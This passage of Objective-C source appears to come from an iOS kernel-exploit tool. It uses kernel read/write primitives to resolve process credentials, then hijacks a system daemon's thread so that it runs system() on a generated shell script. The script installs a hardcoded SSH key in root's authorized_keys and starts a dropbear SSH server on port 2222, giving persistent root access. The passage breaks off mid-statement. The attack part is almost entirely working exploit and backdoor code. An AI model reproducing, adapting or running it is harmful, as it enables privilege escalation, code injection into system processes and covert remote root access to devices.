    uint32_t currentUID = (uint32_t)getuid();
    uint32_t currentEUID = (uint32_t)geteuid();

    // ============================================================
    // PHASE A — read-only recon (zero writes, zero risk)
    // ============================================================
    fprintf(stderr, "INTEGRAL: === PHASE A === read-only recon\n");
    [self append:@"=== PHASE A: read-only recon ==="];

    // A1: Resolve OUR process
    // v87: defer parking across the entire A1+A2 batch — one park at the end.
    krw_defer_parking(1);
    uint64_t c = 0, t = 0, p = 0, thread = 0, tro = 0, credential = 0;
    BOOL resolved = [self chainResolveFull:getpid() c:&c t:&t p:&p
                                    thread:&thread tro:&tro
                               credential:&credential];
    fprintf(stderr, "INTEGRAL A1: self chain ok=%d proc=%llx uid=%u euid=%u\n",
        resolved, (unsigned long long)p, currentUID, currentEUID);
    [self append:[NSString stringWithFormat:
        @"A1 self chain ok=%d proc=%#llx uid=%u euid=%u pid=%d",
        resolved, p, currentUID, currentEUID, getpid()]];

    // A2: Read proc+0x18 -> p_ro -> p_ro+0x30 -> ucred
    uint64_t myProcRo = 0, myUcred = 0;
    if (p) krw_kreadbuf(p + 0x18, &myProcRo, sizeof(myProcRo));
    if ([self chainLooksLikeKernelPointer:myProcRo])
        krw_kreadbuf(myProcRo + 0x30, &myUcred, sizeof(myUcred));
    fprintf(stderr, "INTEGRAL A2: proc=%llx procRo=%llx ucred=%llx\n",
        (unsigned long long)p, (unsigned long long)myProcRo,
        (unsigned long long)myUcred);
    [self append:[NSString stringWithFormat:
        @"A2 proc=%#llx proc_ro=%#llx ucred=%#llx", p, myProcRo, myUcred]];
    krw_defer_parking(0); // v87: end A1+A2 batch — single park

    // v75: bail only when ucred is missing — that's what escalation needs.
    // chainResolveFull may return NO for unrelated reasons (e.g. thread
    // at T+0x50 reads comm bytes instead of a pointer — v74 log proof).
    if (![self chainLooksLikeKernelPointer:myUcred]) {
        [self append:@"A2 BAIL ucred not resolved — ANE budget likely exhausted"];
        krw_kread_bulk_session_end();
        return KRWStatusANEExhausted;
    }

    // v85: A3 ucred dump SKIPPED — costs 6 windows + 1 park = 7 F2-B ops.
    // The uid/euid values are already in A2's chain; B3 does not need this.
    uint8_t myUcredWindow[0x60];
    memset(myUcredWindow, 0, sizeof(myUcredWindow));
    [self append:@"A3 SKIP ucred dump elided (saves 7 ANE loads)"];

    // v76: A4 proc dump SKIPPED — it read 0x600 bytes linearly (96 KBULK
    // windows) for a diagnostic scan that nothing consumes.  v75 proved it
    // eats 50 windows before code-54 hits, starving A5/A6/B.  The ucred
    // dump in A3 already has the authoritative uid/euid values.
    [self append:@"A4 SKIP proc dump elided (saves ~50 ANE loads for A5/B)"];

    // v79: A5 re-enabled (needed for root identity), A6 stays skipped
    // (killed 2/3 runs; launchd provides the same uid=0 source)
    uint64_t launchdProcRo = 0, launchdUcred = 0;
    uint64_t kernelProcRo = 0, kernelCredPtr = 0;
    uint32_t kernelUID = UINT32_MAX;

    // A5: Resolve launchd (PID 1)
    // v87: defer parking across the entire A5 batch — one park at the end.
    krw_defer_parking(1);
    uint64_t lc = 0, lt = 0, lp = 0, lthread = 0, ltro = 0, lcred = 0;
    BOOL lResolved = [self chainResolveFull:1 c:&lc t:&lt p:&lp
                                     thread:&lthread tro:&ltro
                                 credential:&lcred];
    launchdProcRo = 0; launchdUcred = 0;
    if (lp) krw_kreadbuf(lp + 0x18, &launchdProcRo, sizeof(launchdProcRo));
    if ([self chainLooksLikeKernelPointer:launchdProcRo])
        krw_kreadbuf(launchdProcRo + 0x30, &launchdUcred, sizeof(launchdUcred));
    fprintf(stderr, "INTEGRAL A5: launchd ok=%d proc=%llx procRo=%llx ucred=%llx\n",
        lResolved, (unsigned long long)lp, (unsigned long long)launchdProcRo,
        (unsigned long long)launchdUcred);
    [self append:[NSString stringWithFormat:
        @"A5 launchd ok=%d proc=%#llx proc_ro=%#llx ucred=%#llx",
        lResolved, lp, launchdProcRo, launchdUcred]];
    krw_defer_parking(0); // v87: end A5 batch — single park

    // v85: A5b launchd ucred dump SKIPPED — costs 6 windows + 1 park = 7 F2-B ops.
    // A5 already resolved launchdProcRo and launchdUcred which is all B2/B3 need.
    [self append:@"A5b SKIP launchd ucred dump elided (saves 7 ANE loads)"];

    // v79: A6 SKIP — kernel_task chain walk killed 2/3 runs in v77b.
    // launchd (A5) provides the same uid=0 identity.
    [self append:@"A6 SKIP — kernel_task chain walk disabled (panic risk, launchd suffices)"];

    // A7: Filesystem checks
    const char *fsChecks[] = {"/etc/passwd", "/bin/sh", "/bin/ls",
        "/usr/bin/ssh", "/usr/sbin/sshd", "/usr/bin/dropbear",
        "/var/jb/usr/sbin/sshd", NULL};
    for (int i = 0; fsChecks[i]; i++) {
        int exists = access(fsChecks[i], F_OK) == 0;
        int execable = access(fsChecks[i], X_OK) == 0;
        fprintf(stderr, "INTEGRAL A7: %s exists=%d exec=%d\n",
            fsChecks[i], exists, execable);
        [self append:[NSString stringWithFormat:
            @"A7 %s exists=%d exec=%d", fsChecks[i], exists, execable]];
    }

    [self append:@"=== PHASE A COMPLETE ==="];

    // A7b: Dropbear in app bundle (always run — no ANE cost)
    NSString *dropbearBundle = [[NSBundle mainBundle] pathForResource:@"dropbear"
                                                              ofType:nil];
    NSString *dropbearAux = [[NSBundle mainBundle] pathForAuxiliaryExecutable:@"dropbear"];
    fprintf(stderr, "INTEGRAL A7b: dropbear bundle=%s aux=%s\n",
        dropbearBundle ? [dropbearBundle UTF8String] : "nil",
        dropbearAux ? [dropbearAux UTF8String] : "nil");
    [self append:[NSString stringWithFormat:
        @"A7b dropbear_bundle=%@ dropbear_aux=%@",
        dropbearBundle ?: @"nil", dropbearAux ?: @"nil"]];

    // ============================================================
    // PHASE B — safe writes (scratch test + uid escalation)
    // ============================================================
    fprintf(stderr, "INTEGRAL: === PHASE B === safe writes\n");
    [self append:@"=== PHASE B: safe writes ==="];

    // B1: Write test on reversible scratch
    uint64_t scratch = info.reversibleScratchBase;
    size_t scratchSize = info.reversibleScratchSize;
    fprintf(stderr, "INTEGRAL B1: scratch=%llx size=%zx\n",
        (unsigned long long)scratch, scratchSize);
    [self append:[NSString stringWithFormat:
        @"B1 scratch=%#llx size=%#zx", scratch, scratchSize]];

    // v89: B1 scratch test SKIPPED — proven in v78, v85, v88 (5 consecutive
    // passes).  Saves ~6 ANE ops for the B3 escalation write.
    BOOL writeTestOK = YES;
    [self append:[NSString stringWithFormat:
        @"B1 SKIP scratch test (v89: proven 5x, saves ~6 ops) scratch=%#llx",
        scratch]];

    // v164: B1b -- MESURE PURE: marche de la liste des uthread de notre proc.
    // Les notes v162 ci-dessous sont conservees pour l'historique ; le bloc S2
    // a ete remplace par la marche de liste (voir plus bas).
    //
    // Le moteur duo (RCAcquireTargetTaskPort, duo_milestone.m:7318) lit, pour le
    // premier thread de la tache cible :
    //     tro  = *(thread + thread_t_tro)          table amont : 0x428
    //     owner= *(tro + thread_ro_owner)          table amont : 0x0
    //     task = *(tro + thread_ro_task)           MESURE v150 : 0x28
    //     exc  = *(tro + thread_ro_exc_actions)    MESURE v150 : 0x30
    // et exige owner == thread, task == targetTask, exc == 0.
    //
    // Mesure v150 : l'objet a thread+0x370 de NOTRE thread porte bien notre
    // tache a +0x28 et un pointeur a +0x30, mais il ne contient AUCUN champ
    // pointant vers le thread (+0x00/+0x08 sont son maillon de liste, +0x10 n'est
    // pas un pointeur).  Donc thread+0x370 n'est pas le thread_ro, ou
    // thread_ro_owner n'est pas 0x0.
    //
    // On mesure ici thread+0x428 (la valeur de la table amont) sur notre thread,
    // et on dumpe l'objet obtenu sur une plage bornee, en signalant le champ qui
    // vaut notre thread (owner), notre tache (task) et un pointeur (exc_actions).
    //
    // KRW_TRO_OFFSET permet de tester un autre offset sans rebuild.
    // KRW_TRO_CHUNK=0..1 : 0x100 octets par tranche, 16 lectures.
    //
    // Aucune ecriture noyau.  Aucun saut : toutes les lectures sont dans la
    // plage bornee de l'objet resolu.
    BOOL escalated = NO;
    BOOL heapWriteOK = YES;
    uint64_t selfPort = 0, ipcSpace = 0, ipcTable = 0;
    uint64_t launchdTask = 0, launchdPort = 0;
    int freeIdx = -1;
    uint64_t freeEntryAddr = 0;
    uint32_t freeIeBits = 0;
    uint64_t taskAddr = 0;
    int b1bOps = 0;
    const int B1B_BUDGET = 42;
    const uint64_t kVA39 = 0x7FFFFFFFFFULL;
    const uint64_t kSign39 = 0x4000000000ULL;

    // v162 : hisse AVANT le premier goto.  Une declaration __strong (ARC) ne
    // peut pas etre sautee par un goto -- c'est l'erreur de build de v144.
    NSString *chunkEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_TRO_OFFSET"];
    long troOffset = chunkEnv.length ? strtol(chunkEnv.UTF8String, NULL, 0) : 0x428;
    if (troOffset < 0) troOffset = 0;
    if (troOffset > 0x2000) troOffset = 0x2000;

    NSString *chunkEnv2 = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_TRO_CHUNK"];
    long troChunk = chunkEnv2.length ? strtol(chunkEnv2.UTF8String, NULL, 0) : 0;
    if (troChunk < 0) troChunk = 0;
    if (troChunk > 1) troChunk = 1;

    // v164 : offsets de la liste des uthread, pilotables sans rebuild.
    NSString *uheadEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_UHEAD"];
    long uhead = uheadEnv.length ? strtol(uheadEnv.UTF8String, NULL, 0) : 0x90;
    if (uhead < 0) uhead = 0x90;
    if (uhead > 0x800) uhead = 0x800;

    NSString *ulinkEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_ULINK"];
    long ulink = ulinkEnv.length ? strtol(ulinkEnv.UTF8String, NULL, 0) : 0x118;
    if (ulink < 0) ulink = 0x118;
    if (ulink > 0x800) ulink = 0x800;

    // v167 : 1 = experience signaux (handler + blocage + raise), 0 = temoin.
    NSString *sigExpEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_SIGEXP"];
    long sigExp = sigExpEnv.length ? strtol(sigExpEnv.UTF8String, NULL, 0) : 0;
    if (sigExp < 0) sigExp = 0;
    if (sigExp > 1) sigExp = 1;

    uint64_t (^dec39)(uint64_t) = ^uint64_t(uint64_t raw) {
        uint64_t v = raw & kVA39;
        if (v & kSign39) v |= ~kVA39;
        return v;
    };
    // v147 : la table IPC est un pointeur ETIQUETE (SMR).  Mesure v146a :
    // *(space+0x48) = 0xffffffde1ef1a019 -> les 5 bits bas sont une etiquette,
    // pas une adresse.  Le moteur duo applique RCDecodeSMRPointer ; on reprend
    // exactement sa regle (signe mis : on efface 0x1f ; signe absent : on
    // efface 0x3fff et on force le signe).
    uint64_t (^smr)(uint64_t) = ^uint64_t(uint64_t raw) {
        uint64_t v = raw & kVA39;
        if ((v & kSign39) == 0) {
            if (!v) return 0;
            v = (v & ~UINT64_C(0x3fff) & ~kSign39) | kSign39;
        } else {
            v &= ~UINT64_C(0x1f);
        }
        if (v & kSign39) v |= ~kVA39;
        return v;
    };
    BOOL (^safe)(uint64_t) = ^BOOL(uint64_t a) {
        return a != 0 && (a & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL;
    };

    if (p && [self chainLooksLikeKernelPointer:myUcred] && krw_is_f2b_available()) {

        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        mach_port_t selfThreadName = mach_thread_self();
        [self writeRunLog:[NSString stringWithFormat:
            @"B1b_SYNC v200 slide=%#llx selfpid=%d thread_name=%u tro=%#lx "
            @"chunk=%ld",
            slide, getpid(), (unsigned)selfThreadName, troOffset, troChunk]];

        // ===== S1: notre tache -> notre espace IPC -> notre port de thread =====
        uint64_t task = p + 0x768;
        if (!safe(task)) {
            [self writeRunLog:@"S1 ABORT task non canonique"];
            goto b1b_done;
        }
        uint64_t space = 0, rawTable = 0, table = 0;
        if (krw_kreadbuf(task + 0x310, &space, sizeof(space)) != KRWStatusOK) {
            [self writeRunLog:@"S1 ABORT itk_space illisible"];
            goto b1b_done;
        }
        b1bOps++;
        space = dec39(space);
        if (!safe(space) ||
            krw_kreadbuf(space + 0x48, &rawTable, sizeof(rawTable)) !=
                KRWStatusOK) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT espace/table illisibles space=%#llx", space]];
            goto b1b_done;
        }
        b1bOps++;
        table = smr(rawTable);

        uint64_t index = (uint64_t)selfThreadName >> 8;
        uint64_t entryAddr = table + index * 0x18;
        uint64_t entry[3] = {0, 0, 0};
        if (!safe(table) || !safe(entryAddr) ||
            krw_kreadbuf(entryAddr, entry, sizeof(entry)) != KRWStatusOK) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT entree IPC illisible table=%#llx entry=%#llx",
                table, entryAddr]];
            goto b1b_done;
        }
        b1bOps++;
        uint64_t port = dec39(entry[0]);
        uint32_t ieBits = (uint32_t)(entry[1] & 0xffffffffULL);
        if (!(ieBits & UINT32_C(0x10000))) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT entree IPC non vivante ie_bits=%#x", ieBits]];
            goto b1b_done;
        }
        if (!safe(port) || !safe(port + 0x50)) {
            [self writeRunLog:@"S1 ABORT port non canonique"];
            goto b1b_done;
        }
        uint32_t portBits = 0;
        if (krw_kreadbuf(port, &portBits, sizeof(portBits)) != KRWStatusOK) {
            [self writeRunLog:@"S1 ABORT io_bits du port illisible"];
            goto b1b_done;
        }
        b1bOps++;
        if ((portBits & 0xffU) != 13) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT le port n est pas un port de controle de thread "
                @"io_bits=%#x", portBits]];
            goto b1b_done;
        }
        uint64_t rawKobj = 0;
        if (krw_kreadbuf(port + 0x50, &rawKobj, sizeof(rawKobj)) != KRWStatusOK) {
            [self writeRunLog:@"S1 ABORT kobject illisible"];
            goto b1b_done;
        }
        b1bOps++;
        uint64_t thread = dec39(rawKobj);
        [self writeRunLog:[NSString stringWithFormat:
            @"S1 proc=%#llx task=%#llx port=%#llx thread=%#llx ops=%d",
            p, task, port, thread, b1bOps]];
        if (!safe(thread)) {
            [self writeRunLog:@"S1 ABORT thread non canonique"];
            goto b1b_done;
        }

        // ===== S37 (v200): diagnostic syscall + armement du second fil =====
        //
        // v196 : TOUTES les ecritures passent (56 operations, 12/12 pour la
        // charge utile), mais le signal n'est pas livre en 10 s.
        //   S33_WAIT essai=0..4 siglist=0x40000000 livre=0
        // v189 avait livre au 4e essai ; ici 5 essais n'ont pas suffi.  La
        // livraison depend du reveil du fil bloque, qui ne se commande pas.
        //
        // Contrainte mesurée : l'ANE est tres charge sur ce run (72 reprises
        // "no ANE resources" pour 56 operations).  Multiplier les operations
        // n'est donc pas la bonne voie.
        //
        // v200 a ajoute l'attente longue et le signal laisse arme.  v200 ajoute
        // la piece qui manquait : le REVEIL.
        //
        // Mesure v200 : le fil est bloque dans un appel systeme
        //   pc=0x245f091e4 (libsystem_kernel)  lr=0x245f171a4 (= _exit, notre
        //   ecriture de v196)  sp=0x16c032f90
        // et son etat sauvegarde n'a pas bouge depuis v194 : il ne s'est jamais
        // reveille.  Poser l'AST met le bit en memoire mais ne reveille pas un
        // fil qui dort dans un appel systeme.
        //
        // Le fork resout exactement ce probleme : il poste des notifications
        // Darwin que la cible ecoute, ce qui lui fait recevoir un message et
        // donc revenir de son appel systeme — le noyau livre alors le signal
        // en attente.  Pour powerd, "com.apple.system.powerstate" est le nom
        // evident ; on en poste plusieurs en rotation.
        //
        // notify_post ne coute aucune operation KRW : on peut en poster des
        // centaines sans toucher au budget de l'ANE.
        //
        // v200 a mesure que cela ne suffit pas : 61 notifications postees,
        // siglist toujours a 0x40000000 apres 60 s.  Le bit etait arme depuis
        // v194, et un bit deja arme ne declenche plus le chemin de mise en file
        // du noyau.
        //
        // v200 ajoute deux choses :
        //   - a chaque tour, le bit est EFFACE puis REPOSE, pour que le noyau
        //     voie une nouvelle mise en file et declenche son chemin de reveil ;
        //   - un reveil par SystemConfiguration en tache de fond, comme le
        //     fork : ouvrir une connexion XPC a configd met du trafic dans le
        //     systeme et reveille des fils serveur.
        //
        // v200 a mesure que cela ne suffit toujours pas : 35 notifications,
        // re-mise en file a chaque tour, siglist toujours a 0x40000000.
        //
        // v200 ajoute deux choses :
        //   - le DIAGNOSTIC de l'appel systeme : on lit notre propre memoire
        //     autour du pc du fil (le cache partage est mappe a la meme
        //     adresse), ce qui donne le numero d'appel systeme.  C'est gratuit,
        //     aucune operation KRW ;
        //   - l'armement du SECOND fil de powerd, avec le signal 30.  v181 et
        //     v183 ont denombre au moins deux fils ; le premier dort depuis
        //     v194, le second n'a jamais ete arme.
        //
        // KRW_INJECT=0 : aucun armement, on se contente de relever.
        {
            int (^wF2B)(uint64_t, uint64_t) = ^int(uint64_t a, uint64_t v) {
                for (int i = 0; i < 3; i++) {
                    int st = krw_kwrite64_f2b(a, v);
                    if (st == KRWStatusOK) return st;
                    usleep(150000);
                }
                return KRWStatusPrimitiveFailed;
            };
            int (^rK)(uint64_t, void *, size_t) = ^int(uint64_t a, void *o,
                                                        size_t n) {
                for (int i = 0; i < 3; i++) {
                    int st = krw_kreadbuf(a, o, n);
                    if (st == KRWStatusOK) return st;
                    usleep(150000);
                }
                return KRWStatusPrimitiveFailed;
            };

            const char *injEnv = getenv("KRW_INJECT");
            int inject = injEnv ? atoi(injEnv) : 1;
            const char *pidEnv = getenv("KRW_TARGET_PID");
            int targetPid = pidEnv ? atoi(pidEnv) : 51;
            const char *pubEnv = getenv("KRW_PUBKEY");
            NSString *pubKey = pubEnv && pubEnv[0]
                ? [NSString stringWithUTF8String:pubEnv]
                : @"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPc09Et7glzL/oEbJ2JNmqCNTkpXwQidbjcB9TlpABlA terminus-root";

            // ---------- 1) le script, dans notre conteneur ----------
            NSString *docDir = NSSearchPathForDirectoriesInDomains(
                NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
            NSString *scriptPath = [docDir
                stringByAppendingPathComponent:@"x.sh"];
            NSString *proofPath = [docDir stringByAppendingPathComponent:@"r"];
            if (inject) {
                [[NSFileManager defaultManager] removeItemAtPath:proofPath
                                                          error:nil];
            }
            NSString *bundlePath = [[NSBundle mainBundle] bundlePath];
            NSString *dropbearPath = [bundlePath
                stringByAppendingPathComponent:@"dropbear"];
            NSString *dropbearKeyPath = [bundlePath
                stringByAppendingPathComponent:@"dropbearkey"];

            if (inject) {
                NSMutableString *script = [NSMutableString string];
                [script appendString:@"#!/bin/sh\n"];
                [script appendFormat:@"P=%@\n", proofPath];
                [script appendFormat:@"DB=%@\n", dropbearPath];
                [script appendFormat:@"DBK=%@\n", dropbearKeyPath];
                [script appendString:@"{\n"];
                [script appendString:@"  echo '=== TERMINUS ROOT ==='\n"];
                [script appendString:@"  id\n"];
                [script appendString:
                    @"  echo \"uid=$(id -u) euid=$(id -u) pid=$$\"\n"];
                [script appendString:@"  echo '--- /private/var/root ---'\n"];
                [script appendString:
                    @"  ls -la /private/var/root 2>&1 | head -30\n"];
                [script appendString:@"  echo '--- /private/var/db ---'\n"];
                [script appendString:
                    @"  ls -la /private/var/db 2>&1 | head -20\n"];
                [script appendString:@"  echo '--- launchctl list ---'\n"];
                [script appendString:@"  launchctl list 2>&1 | head -20\n"];
                [script appendString:@"  echo '--- /etc/sudoers ---'\n"];
                [script appendString:@"  ls -la /etc/sudoers 2>&1\n"];
                [script appendString:
                    @"  echo '--- ecriture /Library/LaunchDaemons ---'\n"];
                [script appendString:
                    @"  (echo t > /Library/LaunchDaemons/terminus_test) "
                    @"2>&1 && echo OK || echo ECHEC\n"];
                [script appendString:@"  echo '--- ecriture /etc ---'\n"];
                [script appendString:
                    @"  (echo t > /etc/terminus_test) 2>&1 && echo OK "
                    @"|| echo ECHEC\n"];
                [script appendString:@"} > \"$P\" 2>&1\n"];

                [script appendString:@"mkdir -p /private/var/root/.ssh\n"];
                [script appendString:@"chmod 700 /private/var/root/.ssh\n"];
                [script appendString:
                    @"cat > /private/var/root/.ssh/authorized_keys "
                    @"<<'TERMKEY'\n"];
                [script appendFormat:@"%@\n", pubKey];
                [script appendString:@"TERMKEY\n"];
                [script appendString:
                    @"chmod 600 /private/var/root/.ssh/authorized_keys\n"];
                [script appendString:
                    @"ls -la /private/var/root/.ssh >> \"$P\" 2>&1\n"];
                [script appendString:
                    @"echo 'authorized_keys pose' >> \"$P\"\n"];

                [script appendString:@"if [ -x \"$DB\" ]; then\n"];
                [script appendString:@"  echo 'dropbear present' >> \"$P\"\n"];
                [script appendString:@"  if [ -x \"$DBK\" ]; then\n"];
                [script appendString:
                    @"    \"$DBK\" -t rsa -f /private/var/tmp/terminus_host_rsa "
                    @"> /private/var/tmp/terminus_key.log 2>&1\n"];
                [script appendString:
                    @"    \"$DBK\" -t ed25519 "
                    @"-f /private/var/tmp/terminus_host_ed25519 "
                    @">> /private/var/tmp/terminus_key.log 2>&1\n"];
                [script appendString:
                    @"    nohup \"$DB\" -F -E "
                    @"-r /private/var/tmp/terminus_host_rsa "
                    @"-r /private/var/tmp/terminus_host_ed25519 "
                    @"-p 2222 > /private/var/tmp/terminus_dropbear.log "
                    @"2>&1 &\n"];
                [script appendString:@"  else\n"];
                [script appendString:
                    @"    nohup \"$DB\" -F -E -R -p 2222 "
                    @"> /private/var/tmp/terminus_dropbear.log 2>&1 &\n"];
                [script appendString:@"  fi\n"];
                [script appendString:
                    @"  echo \"dropbear lance pid=$!\" >> \"$P\"\n"];
                [script appendString:@"else\n"];
                [script appendString:@"  echo 'dropbear ABSENT' >> \"$P\"\n"];
                [script appendString:@"fi\n"];
                [script appendString:@"sleep 3\n"];
                [script appendString:
                    @"cat /private/var/tmp/terminus_dropbear.log >> \"$P\" "
                    @"2>&1\n"];
                [script appendString:@"while : ; do sleep 3600 ; done\n"];

                NSError *werr = nil;
                BOOL wOK = [script writeToFile:scriptPath atomically:YES
                                      encoding:NSUTF8StringEncoding error:&werr];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_SCRIPT ecrit=%d chemin=%@ octets=%lu err=%@",
                    wOK ? 1 : 0, scriptPath, (unsigned long)script.length,
                    werr.localizedDescription ?: @"-"]];
            }

            // ---------- 2) la cible ----------
            uint64_t dc = 0, dt = 0, dp = 0, dthread = 0, dtro = 0, dcred = 0;
            BOOL ok = [self chainResolveFull:targetPid c:&dc t:&dt p:&dp
                                      thread:&dthread tro:&dtro
                                  credential:&dcred];
            b1bOps += 6;
            [self writeRunLog:[NSString stringWithFormat:
                @"S37_TARGET pid=%d ok=%d proc=%#llx inject=%d ops=%d",
                targetPid, ok, dp, inject, b1bOps]];

            if (ok && dp && safe(dp)) {
                uint64_t actAddr = dp + 0x190 + 31 * 8;
                uint64_t trampAddr = dp + 0x190 + 0x100 + 31 * 8;
                uint32_t bit = 1U << 30;

                uint64_t rawFirst = 0;
                uint64_t tUthread = 0, tThread = 0, tSaved = 0, tNeon = 0;
                uint32_t tState = 0, tSiglist = 0, tSigmask = 0;
                uint64_t rawSp = 0, rawPc = 0, rawLr = 0;
                int st1 = rK(dp + 0x90, &rawFirst, sizeof(rawFirst));
                b1bOps++;
                if (st1 == KRWStatusOK) {
                    tUthread = dec39(rawFirst);
                    if (safe(tUthread)) {
                        tThread = tUthread - 0x5d0;
                        rK(tThread + 0x1f0, &tState, sizeof(tState));
                        uint64_t rawSaved = 0, rawNeon = 0;
                        if (safe(tThread + 0x108)) {
                            rK(tThread + 0x108, &rawSaved, sizeof(rawSaved));
                            rK(tThread + 0x118, &rawNeon, sizeof(rawNeon));
                            b1bOps += 3;
                            tSaved = dec39(rawSaved);
                            tNeon = dec39(rawNeon);
                        }
                        uint64_t sigw[2] = {0, 0};
                        if (safe(tUthread + 0xf0)) {
                            rK(tUthread + 0xf0, sigw, sizeof(sigw));
                            b1bOps++;
                            tSiglist =
                                (uint32_t)((sigw[0] >> 32) & 0xffffffffULL);
                            tSigmask =
                                (uint32_t)((sigw[1] >> 32) & 0xffffffffULL);
                        }
                        if (safe(tSaved + 0x100)) {
                            rK(tSaved + 0x100, &rawSp, sizeof(rawSp));
                            rK(tSaved + 0x108, &rawPc, sizeof(rawPc));
                            rK(tSaved + 0xf8, &rawLr, sizeof(rawLr));
                            b1bOps += 3;
                        }
                    }
                }
                uint64_t userSP = rawSp & 0x7fffffffffULL;
                uint64_t frameSP = (userSP - 0x3d0 - 0x80) & ~0xfULL;
                uint64_t payloadAddr = frameSP + 0x1b0 + 16;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_THREAD uthread=%#llx thread=%#llx etat=%#x "
                    @"siglist=%#x sigmask=%#x saved=%#llx neon=%#llx "
                    @"sp=%#llx pc=%#llx lr=%#llx frameSP=%#llx charge=%#llx "
                    @"ops=%d",
                    tUthread, tThread, tState, tSiglist, tSigmask, tSaved,
                    tNeon, userSP, rawPc & 0x7fffffffffULL,
                    rawLr & 0x7fffffffffULL, frameSP, payloadAddr, b1bOps]];

                // Diagnostic : quel appel systeme bloque ce fil ?  Le cache
                // partage est mappe a la meme adresse dans notre processus, donc
                // on lit NOTRE memoire autour du pc : c'est gratuit, aucune
                // operation KRW.  Le stub est de la forme
                //   mov x16, #N   /   svc #0x80   /   (adresse de retour = pc)
                {
                    uint64_t pc = rawPc & 0x7fffffffffULL;
                    uint32_t w[4] = {0, 0, 0, 0};
                    if (pc > 16 && pc < 0x7fffffffffULL) {
                        vm_size_t got = 0;
                        kern_return_t kr = vm_read_overwrite(mach_task_self(),
                            (vm_address_t)(pc - 16), sizeof(w),
                            (vm_offset_t)w, &got);
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S37_SYSCALL pc=%#llx kr=%d octets=%lu "
                            @"m16=%08x m20=%08x m24=%08x m28=%08x",
                            pc, kr, (unsigned long)got, w[0], w[1], w[2],
                            w[3]]];
                        // movz x16, #imm  -> 0xd2800010 | (imm << 5)
                        if ((w[2] & 0xffe0001f) == 0xd2800010) {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S37_SYSCALL_NUM movz x16, #%u",
                                (w[2] >> 5) & 0xffff]];
                        } else if ((w[1] & 0xffe0001f) == 0xd2800010) {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S37_SYSCALL_NUM movz x16, #%u",
                                (w[1] >> 5) & 0xffff]];
                        }
                        // mov x16, #-1 (movn) -> 0x92800010
                        if ((w[2] & 0xffe0001f) == 0x92800010) {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S37_SYSCALL_NUM movn x16, #%u (=-%u)",
                                (w[2] >> 5) & 0xffff,
                                ((w[2] >> 5) & 0xffff) + 1]];
                        } else if ((w[1] & 0xffe0001f) == 0x92800010) {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S37_SYSCALL_NUM movn x16, #%u (=-%u)",
                                (w[1] >> 5) & 0xffff,
                                ((w[1] >> 5) & 0xffff) + 1]];
                        }
                        if (w[3] == 0xd4001001U) {
                            [self writeRunLog:@"S37_SYSCALL_SVC pc-4 = svc #0x80"];
                        }
                    }
                }

                BOOL dejaArme = (tSiglist & bit) != 0;
                BOOL canInject = inject && safe(tNeon) &&
                    ((tNeon & 0xf) == 0) && ((tState & 0xff) == 0x1) &&
                    (frameSP > 0x10000) && (frameSP < userSP);
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_READY canInject=%d dejaArme=%d ops=%d",
                    canInject ? 1 : 0, dejaArme ? 1 : 0, b1bOps]];

                int delivered = 0;
                uint64_t w550 = 0, sigw2[2] = {0, 0};
                int have550 = 0, haveSigw = 0;
                if (canInject) {
                    void *ex = dlsym(RTLD_DEFAULT, "_exit");
                    uint64_t exitAddr = ((uint64_t)(uintptr_t)ex) &
                        0x7fffffffffULL;
                    void *sy = dlsym(RTLD_DEFAULT, "system");
                    uint64_t systemAddr = ((uint64_t)(uintptr_t)sy) &
                        0x7fffffffffULL;
                    uint64_t mySlide = 0, tgSlide = 0;
                    int s1 = rK(p + 0x768 + 0x644, &mySlide, 8);
                    int s2 = rK(dp + 0x768 + 0x644, &tgSlide, 8);
                    b1bOps += 2;
                    uint64_t targetSystem = systemAddr;
                    if (s1 == KRWStatusOK && s2 == KRWStatusOK &&
                        mySlide != 0 && tgSlide != 0 && mySlide != tgSlide) {
                        targetSystem = systemAddr - mySlide + tgSlide;
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_SLIDE lu=%d/%d notre=%#llx cible=%#llx "
                        @"system_local=%#llx system_cible=%#llx _exit=%#llx",
                        s1, s2, mySlide, tgSlide, systemAddr, targetSystem,
                        exitAddr]];

                    // 1) pc = system avec x0 encore nul : system(NULL) est inoffensif
                    int wTramp0 = wF2B(trampAddr, targetSystem);
                    b1bOps++;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_TRAMP0 status=%d ops=%d", wTramp0, b1bOps]];

                    // 2) la charge utile
                    char cmd[200] = {0};
                    snprintf(cmd, sizeof(cmd), "sh %s",
                             scriptPath.fileSystemRepresentation);
                    size_t cmdLen = strlen(cmd);
                    int nq = (int)((cmdLen + 1 + 7) / 8);
                    if (nq > 25) nq = 25;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_CMD longueur=%zu qwords=%d texte=%s", cmdLen, nq,
                        cmd]];
                    uint64_t payload[25];
                    memset(payload, 0, sizeof(payload));
                    memcpy(payload, cmd, cmdLen);
                    int nW = 0;
                    for (int k = 0; k < nq; k++) {
                        if (wF2B(tNeon + 16 + (uint64_t)k * 8, payload[k]) ==
                            KRWStatusOK) {
                            nW++;
                        }
                        b1bOps++;
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_PAYLOAD ecrits=%d/%d ops=%d", nW, nq, b1bOps]];
                    int qst = krw_transport_quiesce(3000);
                    [self writeRunLog:[NSString stringWithFormat:
